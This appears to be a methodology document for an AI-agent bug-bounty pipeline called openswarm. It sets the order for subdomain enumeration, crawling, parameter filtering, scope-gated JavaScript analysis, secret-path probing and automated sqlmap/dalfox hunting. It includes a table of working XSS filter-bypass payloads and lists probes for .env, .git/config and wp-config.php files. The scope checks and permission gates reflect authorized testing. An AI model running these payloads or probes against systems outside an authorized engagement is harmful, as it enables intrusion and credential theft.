# Recon Pipeline — Script Methodology

This document defines the **order and context** for running recon scripts.
Agents must follow this pipeline; each phase depends on outputs from the previous.

---

## How openswarm Pieces Fit Together

```mermaid
graph TD
    classDef node fill:#fff,stroke:#333,stroke-width:2px,color:#000

    subgraph WSTG["knowledge/wstg/"]
        W["OWASP WSTG test cases<br/>110 files across 13 categories"]:::node
    end
    subgraph P["prompts/"]
        P1["info-gathering.md"]:::node
        P2["input-validation.md"]:::node
        P3["authentication.md"]:::node
        P4["... 13 total"]:::node
    end
    subgraph A["agent methodology (inlined)"]
        S1["hunt-xss — inlined XSS methodology"]:::node
        S2["hunt-sqli — inlined SQLi methodology"]:::node
        S3["web2-recon — subdomain/endpoint discovery"]:::node
        S4["... all agents self-contained"]:::node
    end
    subgraph T["scripts/tools/"]
        T1["auto_recon.sh"]:::node
        T2["subdomain-enum.sh"]:::node
        T4["param-extract.sh"]:::node
        T5["cariddi-scan.sh"]:::node
        T6["payloads/xss/payloads.txt"]:::node
    end

    WSTG -->|"reference material"| A
    P -->|"which WSTG tests to run"| A
    A -->|"automated execution"| T
    T4 -->|"gf-*.txt →"| A
    T6 -->|"payloads →"| A

    style WSTG fill:#cce5ff,stroke:#333,color:#000
    style P fill:#e0f2f1,stroke:#333,color:#000
    style A fill:#ffcccc,stroke:#333,color:#000
    style T fill:#ffe5cc,stroke:#333,color:#000
```

**How an agent uses all four:**

1. **`prompts/`** — Agent reads the WSTG checklist for the current phase (e.g., `input-validation.md` lists WSTG-INPV-01 for reflected XSS).
2. **Agent methodology (inlined)** — Each agent carries its full hunt tradecraft in its system prompt (payloads, detection patterns, bypass techniques); no separate skill file read.
3. **`scripts/tools/`** — Agent runs the automation scripts (e.g., `param-extract.sh` → `gf-xss.txt` → fire payloads from `payloads/xss/payloads.txt`).
4. **`knowledge/wstg/`** — Agent references the full OWASP WSTG guide for in-depth technique validation.

| Layer | Directory | Role | Content |
|-------|-----------|------|---------|
| Reference | `knowledge/wstg/` | Full OWASP WSTG methodology | 96 test cases across 13 categories |
| Checklist | `prompts/` | Which WSTG tests to run | 13 brief test lists (WSTG-INFO-01, WSTG-INPV-01, etc.) |
| Tactical | `.opencode/agents/` | How to execute each hunt (inlined) | 74+ self-contained agent workflows with commands, payloads, bypass chains |
| Automation | `scripts/tools/` | Run the recon pipeline | 9 scripts + payloads file + orchestrator |

---

## Phase 0: Prerequisites

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `dns-bruteforce.sh` | DNS brute-force (puredns required — not auto-installed) | Subdomain discovery | `domain` → `subdomains/puredns-subdomains.txt` + staged `subdomains/dns-vhost.txt` |
| `subdomain-enum.sh` | Passive subdomain enum (subfinder + assetfinder + findomain → httpx) | Always run first | `domain` → `subdomains/alive-domains.txt`, `subdomains/https-subs.txt`, `subdomains/httpx-raw.txt` |
| `zone-transfer.sh` | AXFR check against NS servers | Subdomain discovery | `domain` → zone transfer results |
| `github-dork.sh` | GitHub code search via `gh` | Subdomain discovery | `domain` → dork results (skipped if `gh` not logged in) |

**Order:** `subdomain-enum.sh` → `dns-bruteforce.sh` → `vhost-fuzz.sh` → `merge-dns-vhost.sh` (operator-approved) → `zone-transfer.sh` → `github-dork.sh`

---

## Phase 1: Web Crawling & Live Collection

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `auto_recon.sh` (crawl phase) | Waymore + gospider + katana → uro merge | After subdomain enum | `subdomains/https-subs.txt` → `crawl/crawledurls.txt`, `merged-crawl.txt` |
| `web-waymore.sh` | Passive URLs (Wayback, CommonCrawl, AlienVault, URLScan) | Standalone or via auto_recon | `waygauurls.txt` |
| `web-gospider.sh` | Active crawl via gospider + URL extract | Standalone or via auto_recon | `alivesubsurls.txt` |
| `web-katana.sh` | Active crawl via katana | Standalone or via auto_recon | `cleansubskatanaurls.txt` |
| `dir-bruteforce.sh` | **AI-driven** ffuf wrapper with intents, profiles, evidence. NOT auto-scanned — AI decides per host. | AI decides after recon | `dir-bruteforce.sh --plan <file>` → `directories/` |
| `vhost-fuzz.sh` | ffuf vhost fuzzing with baseline Content-Length | After crawl | domain → `vhost/` (baseline + 2 JSONs) + staged `subdomains/dns-vhost.txt` |

**Order:** `auto_recon.sh` → `vhost-fuzz.sh` (dirbust is AI-driven, not auto)

---

## Phase 2: Parameter & Vulnerability Filtering

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `param-extract.sh` | Extract URLs with `?` params, API/IDOR routes + filter via gf patterns. `--prepare` adds filter.sh parity (scope filter + httpx liveness; sends traffic and overwrites curated outputs) | After crawl | `crawledurls.txt` → `params/param-urls.txt`, `api-candidates.txt`, `idor-candidates.txt`, `api-param-candidates.txt`, `idor-param-candidates.txt`, `gf-*.txt` |

**Vulnerability classes filtered by gf patterns:**

| Pattern | Target | File | When to use |
|---------|--------|------|-------------|
| `xss` | Reflected/DOM XSS | `gf-xss.txt` | Test params reflecting in responses |
| `sqli` | SQL injection | `gf-sqli.txt` | Test params with DB-backed endpoints |
| `ssrf` | Server-side request forgery | `gf-ssrf.txt` | Test params that fetch URLs (`url=`, `path=`) |
| `ssti` | Server-side template injection | `gf-ssti.txt` | Test params fed into templates |
| `lfi` | Local file inclusion | `gf-lfi.txt` | Test params reading files (`file=`, `page=`) |
| `redirect` | Open redirect | `gf-redirect.txt` | Test redirect params (`redirect=`, `next=`) |
| `idor` | Insecure direct object reference | `gf-idor.txt` | Test object ID params (`id=`, `user_id=`) |
| `rce` | Remote code execution | `gf-rce.txt` | Test params passed to `exec()`, `system()` |
| `rfi` | Remote file inclusion | `gf-rfi.txt` | Test params including remote files |
| `cmdi` | Command injection | `gf-cmdi.txt` | Test params in shell commands |
| `xxe` | XML external entity | `gf-xxe.txt` | Test XML-parsing endpoints |
| `debug_logic` | Debug endpoints | `gf-debug-logic.txt` | Test for debug/info leakage |
| `interestingparams` | Misc interesting params | `gf-interestingparams.txt` | Review manually |
| `graphql` | GraphQL introspection/discovery (`/graphql`, `/graphiql`, `query=`) | `gf-graphql.txt` | Test GraphQL API endpoints |
| `file-upload` | File upload endpoints (multipart, `upload=`, `/avatar`, `/import`) | `gf-file-upload.txt` | Test unrestricted file upload |
| `source-leak` | Source/secret exposure (`.git`, `.env`, `backup`, `config`, `credentials`) | `gf-source-leak.txt` | Check for code/secret leaks |
| `springboot` | Spring Boot actuators (`/actuator/*`, `/heapdump`, `/env`, `/jolokia`) | `gf-springboot.txt` | Test Spring Boot debug endpoints |
| `laravel` | Laravel debug (`_debug_bar`, `_ignition`, `telescope`, `horizon`) | `gf-laravel.txt` | Test Laravel debug/info leakage |
| `aspnet` | ASP.NET (`__VIEWSTATE`, `.aspx`, `.asmx`, `.svc`, `web.config`, `Trace.axd`) | `gf-aspnet.txt` | Test ASP.NET info disclosure |
| `websocket` | WebSocket endpoints (`ws://`, `wss://`, `/socket.io`, `/signalr`) | `gf-websocket.txt` | Test WebSocket security |
| `nosqli` | NoSQL injection operators (`$where`, `$regex`, `$ne`, mongoose/mongo) | `gf-nosqli.txt` | Test NoSQL injection |
| `oauth` | OAuth/OIDC flows (`/authorize`, `/token`, `client_id`, `redirect_uri`) | `gf-oauth.txt` | Test OAuth misconfigurations |
| `saml` | SAML SSO (`SAMLResponse`, `AssertionConsumer`, `/adfs/`, `shibboleth`) | `gf-saml.txt` | Test SAML injection/bypass |

---

## Phase 2b: Live JavaScript Collection & Analysis

Only run the non-dry-run downloader after the engagement permission gate. It
filters against the scope file before sending any request, drops
`cdn-cgi/challenge-platform`, blocks cross-host/downgrade redirects, caps each
body, and records a manifest. `live-js.sh` checks `<recon>/urls/`,
`<recon>/crawl/`, and `$HOME/<target>/check/` for `livejslinks.txt`.

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `live-js.sh` | Gated wrapper: download → URL/local lists → analyze | After gate | auto-discovers `livejslinks.txt`; writes `js_files/` + `urls/js_files*.txt` |
| `downloadjs.py` | Scope-filtered live JS downloader (stdlib only; no prompt) | After gate | `livejslinks.txt` + `scope.txt` → `js_files/`, `manifest.tsv`, `in-scope.txt`, `dropped.txt` |
| `analyzejs.py` | Offline static lead extraction from downloaded JS | After download | `js_files/` + manifest → `js_files/analysis.md` |
| `linkfinder.sh` | Venv-activated LinkFinder wrapper (optional corroborator) | After download | `js_files/files/` → CLI endpoints; filters namespace noise |

```bash
# Wrapper defaults: <recon>/scope/scope-engagement.txt, then scope.txt
bash scripts/tools/live-js.sh <target> --dry-run   # counts/lists only, no traffic
bash scripts/tools/live-js.sh <target>             # after permission gate

# Direct tools (generic paths; replace placeholders)
python3 scripts/tools/downloadjs.py \
  --input /path/to/livejslinks.txt --scope-file /path/to/scope.txt --dry-run
python3 scripts/tools/downloadjs.py \
  --input /path/to/livejslinks.txt --scope-file /path/to/scope.txt
python3 scripts/tools/analyzejs.py \
  --input /path/to/js_files --scope-file /path/to/scope.txt
```

`analyzejs.py` reports API hosts/paths, source/sink indicators, redirect and
postMessage leads, prototype/path/auth/CORS patterns, source maps, and
best-effort redacted secret-like strings. P1/P2/P3 are review priorities, not
severity or proof. It accepts the downloader's `manifest.tsv` or a JSON
manifest using `url`/`source_url` and `path`/`file`.

Both tools default to the current directory and accept `JS_INPUT` / `JS_SCOPE`
(downloader) or `JS_ANALYSIS_INPUT` / `JS_ANALYSIS_SCOPE` (analyzer) overrides.

```bash
# Optional corroboration: LinkFinder over already-downloaded local JS
bash scripts/tools/linkfinder.sh -i /path/to/js_files/files

# Raw output without namespace-noise filtering
LINKFINDER_RAW=1 bash scripts/tools/linkfinder.sh -i /path/to/js_files/files
```

`linkfinder.sh` activates the LinkFinder venv automatically and defaults to
`-o cli`. It scans local files by default; live URL input and `-d` require
`LINKFINDER_ALLOW_NETWORK=1` after the engagement gate.

Bare scope entries follow `scope-checker.py` semantics (host plus subdomains).
Use `--exact-scope` when the program authorizes only exact hostnames; an
`exact:` or `=` prefix on a scope line also forces an exact match. Use
`--deny-host <host>` to exclude a host that technically matches scope but must
not be tested. Every result is a lead requiring manual validation; the analyzer
does not execute JavaScript or send requests. It scans `.js`/`.mjs`/`.cjs`
(plus `.map` with `--include-maps`), skips files over the byte cap, and lists
skipped files in the report.

---

## Phase 3: Secrets & Info Disclosure Scanning

| Script | Purpose | When | Input → Output |
|--------|---------|------|----------------|
| `cariddi-scan.sh` | Two-pass cariddi scan (intensive + high-value paths) | After crawl | `alive-domains.txt` → `cariddi/cariddi.txt`, `cariddi.html` |

High-value paths probed: `.env`, `.git/config`, `config.json`, `wp-config.php`, `backup.sql`, `error.log`, `laravel.log`, etc.

---

## Phase 4: Automated Hunting

| Script | Purpose | Depends on | Input → Output |
|--------|---------|-----------|----------------|
| `auto-xss.sh` | dalfox (not auto-installed) + manual payload test | `param-extract.sh` | `gf-xss.txt` → `xss/dalfox_results.txt`, `manual_xss_found.txt` |
| `auto-sqli.sh` | sqlmap batch scan | `param-extract.sh` | `gf-sqli.txt` → `sqli/sqlmap_output/` |
| `auto-secrets.sh` | validate cariddi findings via curl | `cariddi-scan.sh` | `cariddi.txt` → `secrets/accessible.txt`, `high_value_confirmed.txt` |

## Phase 5: Full Automation

| Command | Purpose |
|---------|---------|
| `./auto_recon.sh <domain>` | Runs recon phases 0–3 in sequence |
| `./auto-hunt.sh <domain>` | Runs recon + hunt phases 0–7 in sequence |
| `./auto_recon.sh <domain> --skip dns,github` | Skip slow/optional steps |
| `./auto-hunt.sh <domain> --skip xss,sqli` | Skip specific hunt phases |

---

## XSS Payload Testing

When testing endpoints from `gf-xss.txt`, use payloads from `scripts/payloads/xss/payloads.txt`.

**Payloads cover these bypass techniques:**

| Technique | Payload |
|-----------|---------|
| URL-encoded script | `%3Cscript%3Ealert(1)%3C/script%3E` |
| Unicode-escaped | `\u003cscript\u003ealert(1)\u003c/script\u003e` |
| HTML comment break | `<!--><script>alert(1)</script>` |
| Case-mixed tag | `<ScRiPt>alert(1)</sCrIpT>` |
| Double URL-encoded img | `%3Cimg%20src=x%20onerror=alert(%22XSS%22)%3E` |
| JS template literal | `${alert(1)}`, `${alert\`1\`}`, `{alert\`1\`}` |
| Event handler attributes | `"onmouseover=alert(1)//`, `"autofocus/onfocus=alert(1)//` |
| Nested template bypass | `` `"`>'>`${`{${parent`alert`}``}`} ``, `rix4uni\`${alert(1)}\`` |
| Dual event handler | `"><img src=x onerrora=confirm() onerror=confirm(1)>` |
| Null-byte attr injection | `'<00 foo="<a%20href="javascript:alert('XSS-Bypass')">XSS-CLick</00>--%20/` |
| Tag soup RXSS | `">>>>>><marquee>RXSS</marquee></head><abc></script><script>alert(document.cookie)</script><meta` |
| content-visibility XSS | `<form><input value=alert(1)></form><xss oncontentvisibilityautostatechange=Function?.(document.forms[0].elements[0].value)() popover id=x style=display:block;content-visibility:auto>XSS</xss>` |
| Paren-free confirm | `<sCriPt x>(((confirm)))``</scRipt x>` |
| SVG tags | `<svg>...<script>alert('XSS')</script></svg>` |
| SVG onload | `<svg onload=alert('XSS')>` |
| SVG animate | `<svg><animate onbegin=alert('XSS') ...>` |
| SVG image onerror | `<svg><image href=x onerror=alert('XSS')></svg>` |
| SVG foreignObject | `<svg><foreignObject><body><script>alert('XSS')</script></body></foreignObject></svg>` |

**Testing workflow:**

1. Take each URL from `gf-xss.txt`
2. Append/replace each parameter value with payloads from `payloads/xss/payloads.txt`
3. Check if payload renders unescaped in response
4. Watch for: reflected payload in `<script>`, `<img>`, `<svg>`, event handlers, or template literals

---

## Quick Reference Table

| Script | Depends On | Produces |
|--------|-----------|----------|
| `dns-bruteforce.sh` | domain | `subdomains/puredns-subdomains.txt` + staged `subdomains/dns-vhost.txt` |
| `subdomain-enum.sh` | domain | `subdomains/alive-domains.txt`, `subdomains/https-subs.txt`, `subdomains/httpx-raw.txt` |
| `auto_recon.sh` (crawl phase) | `subdomains/https-subs.txt` | `crawl/https-subs.txt` (copy), `crawl/crawledurls.txt`, `crawl/merged-crawl.txt` |
| `param-extract.sh` | `crawledurls.txt` | `params/param-urls.txt`, `gf-*.txt` |
| `live-js.sh` | in-scope `livejslinks.txt` + scope | `js_files/`, `urls/js_files*.txt` |
| `downloadjs.py` | in-scope `livejslinks.txt` + `scope.txt` | `js_files/`, `manifest.tsv`, `in-scope.txt`, `dropped.txt` |
| `analyzejs.py` | `js_files/` + scope + manifest | `js_files/analysis.md` |
| `cariddi-scan.sh` | `alive-domains.txt` | `cariddi/cariddi.txt`, `cariddi.html` |
| `dir-bruteforce.sh` | scan plan (AI-generated) | `directories/` output (evidence, reports) |
| `vhost-fuzz.sh` | domain | `vhost/` output + staged `subdomains/dns-vhost.txt` |
| `merge-dns-vhost.sh` | `subdomains/dns-vhost.txt` | `alive-domains.txt`, `https-subs.txt` (only with explicit approval) |
| `zone-transfer.sh` | domain | zone transfer results |
| `github-dork.sh` | domain | dork results |
| `auto-xss.sh` | gf-filtered XSS candidates | `xss/` dalfox results (not auto-installed) + manual XSS findings |
| `auto-sqli.sh` | `gf-sqli.txt` | `sqli/` sqlmap output |
| `auto-secrets.sh` | `cariddi.txt` | `secrets/` validated findings |
| `auto_recon.sh` | domain | runs all recon scripts |
| `auto-hunt.sh` | domain | runs all recon + hunt scripts |

## Output Structure

```
engagements/recon/<domain>/
├── intel/                    # phase-intel.sh — passive intelligence
│   ├── domain_info_general.txt       # WHOIS (msftrecon not auto-installed) + Scopify
│   ├── azure_tenant_domains.txt      # M365/Azure tenant discovery
│   ├── scopify.txt                   # Scope analysis
│   ├── 3rdparts_misconfigurations.txt # Exposed SaaS (Slack, Jira, GitHub, etc.)
│   ├── spoof.txt                     # SPF/DMARC spoofability
│   └── cloud_enum.txt                # Cloud storage buckets (not auto-installed)
├── subdomains/
│   ├── alive-domains.txt    # httpx-alive bare hosts (subenum parity)
│   ├── https-subs.txt       # httpx-alive HTTPS URLs
│   ├── httpx-raw.txt        # httpx raw output (status + tech)
│   ├── puredns-subdomains.txt # dns-bruteforce.sh output
│   └── dns-vhost.txt        # staged dns-bruteforce + vhost hits (operator-approved merge)
├── crawl/
│   ├── waygauurls.txt / gospider.txt / katana.txt
│   ├── merged-crawl.txt / crawledurls.txt  # filtered live URLs from crawlers
│   ├── allsubsurls.txt      # static-filtered scoped URLs (extracturls.sh)
│   └── alivesubsurls.txt    # httpx-verified alive URLs (extracturls.sh)
├── params/
│   ├── param-urls.txt        # URLs with parameters
│   ├── api-candidates.txt    # path-parameterized / API routes
│   ├── idor-candidates.txt   # object-reference routes
│   ├── api-param-candidates.txt   # API routes with query params
│   ├── idor-param-candidates.txt  # IDOR routes with query params
│   └── gf-*.txt             # gf-pattern-filtered candidates
├── cariddi/
│   ├── cariddi.txt          # findings text
│   └── cariddi.html         # findings HTML
├── directories/             # dir-bruteforce.sh output (evidence + reports)
├── vhost/                   # vhost-fuzz.sh output (baseline + 2 JSONs)
├── dorks/                   # github-dork.sh output
├── xss/                     # auto-xss.sh (dalfox — not auto-installed) + manual
├── sqli/                    # auto-sqli.sh (sqlmap output)
├── secrets/                 # auto-secrets.sh (validated cariddi hits)
├── takeover/                # takeover-scanner.sh — subdomain takeover checks
├── bypass/                  # bypass-403.sh — 403 bypass attempts
├── cloud/                   # cloud-recon.sh — cloud infrastructure enumeration
├── js/                      # extracted JavaScript files
├── ports/                   # port scanning results
├── wordlists/               # wordlist-engine.sh — generated target-specific wordlists
└── evidence/                # validated PoC evidence (per finding subdirectory)
    └── <finding-id>/
        ├── evidence.md      # structured evidence report
        ├── request.txt      # raw HTTP request
        └── screenshot.png   # visual proof
```
